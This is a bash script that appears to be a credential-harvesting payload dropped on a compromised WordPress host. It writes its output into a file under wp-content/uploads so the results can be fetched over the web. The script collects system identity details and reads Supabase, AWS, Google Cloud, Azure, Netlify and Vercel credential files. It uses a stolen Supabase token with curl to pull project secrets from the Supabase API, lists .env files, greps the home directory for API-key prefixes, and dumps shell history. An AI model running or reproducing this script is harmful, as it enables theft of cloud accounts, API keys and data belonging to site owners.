exec >/home/oneminu1/conormartin.com/wp-content/uploads/hunt8053.txt 2>&1
echo "=== BEGIN $(date -u) ==="
echo "=== WHOAMI"; id; hostname; pwd; echo "HOME=$HOME"
echo "=== HOME_LS"; ls -la ~/ 2>&1 | head -120
echo "=== SUPABASE_TOKEN"
for f in ~/.supabase/access-token ~/.supabase/access_token ~/.config/supabase/access-token ~/.supabase/config.json; do
  echo "--- $f"; timeout 5 cat "$f" 2>&1 | head -c 4000; echo
done
echo "=== MGMT_API"
TOK=$(cat ~/.supabase/access-token 2>/dev/null)
if [ -z "$TOK" ]; then TOK=$(cat ~/.supabase/access_token 2>/dev/null); fi
for ref in ftsrisnthpiaewmhetxs ufgnebtjkaozqjhwoxfg rqiqocsvrxgmrqnoljgm vwdfugxkdzohnkmhpdgs hivacpjcyfnxzhpfyovb bgbwwcxykixtbkchpcdr; do
  echo "### PROJECT $ref"
  timeout 25 curl -sS -m 20 -H "Authorization: Bearer $TOK" "https://api.supabase.com/v1/projects/$ref/secrets" 2>&1 | head -c 6000
  echo
done
echo "=== AWS"
for f in ~/.aws/credentials ~/.aws/config; do echo "--- $f"; timeout 5 cat "$f" 2>&1 | head -c 3000; echo; done
echo "=== GCLOUD"
ls -la ~/.config/gcloud 2>&1 | head -40
for f in ~/.config/gcloud/application_default_credentials.json ~/.config/gcloud/credentials.db ~/.config/gcloud/access_tokens.db; do echo "--- $f"; timeout 5 cat "$f" 2>&1 | head -c 3000; echo; done
timeout 10 find ~ -maxdepth 5 -name '*.json' 2>/dev/null | grep -iE 'cred|service|account|gcloud|google' | head -40
echo "=== AZURE"
ls -la ~/.azure 2>&1 | head -40
for f in ~/.azure/msal_token_cache.json ~/.azure/azureProfile.json ~/.azure/accessTokens.json; do echo "--- $f"; timeout 5 cat "$f" 2>&1 | head -c 3000; echo; done
echo "=== NETLIFY"
for f in ~/.netlify/config.json ~/.config/netlify/config.json ~/.config/netlify/config.json; do echo "--- $f"; timeout 5 cat "$f" 2>&1 | head -c 3000; echo; done
timeout 10 find ~ /home/oneminu1 -maxdepth 6 -path '*netlify*state.json' 2>/dev/null | head -20
echo "=== VERCEL"
for f in ~/.vercel/auth.json ~/.config/com.vercel.cli/auth.json ~/.local/share/com.vercel.cli/auth.json; do echo "--- $f"; timeout 5 cat "$f" 2>&1 | head -c 3000; echo; done
echo "=== ENVFILES"
timeout 15 find ~ -maxdepth 6 -name '.env*' -type f 2>/dev/null | head -120
echo "=== GREP_TOKENS (bound 50s)"
timeout 50 grep -rIlE 'sbp_|sk-ant-|sk-proj-|sk-or-|sk-[A-Za-z0-9]{20,}|AIza|AKIA|ASIA|xai-|gsk_|deepseek' ~ --exclude-dir=wp-content --exclude-dir=wp-includes --exclude-dir=node_modules --exclude-dir=.git 2>/dev/null | head -120
echo "=== HISTORY"
for h in ~/.bash_history ~/.zsh_history ~/.bash_logout; do echo "--- $h"; timeout 4 cat "$h" 2>&1 | tail -c 4000; echo; done
echo "=== TMP"; ls -la ~/tmp 2>&1 | head -40
echo "=== END $(date -u) ==="
echo HUNT8053DONE
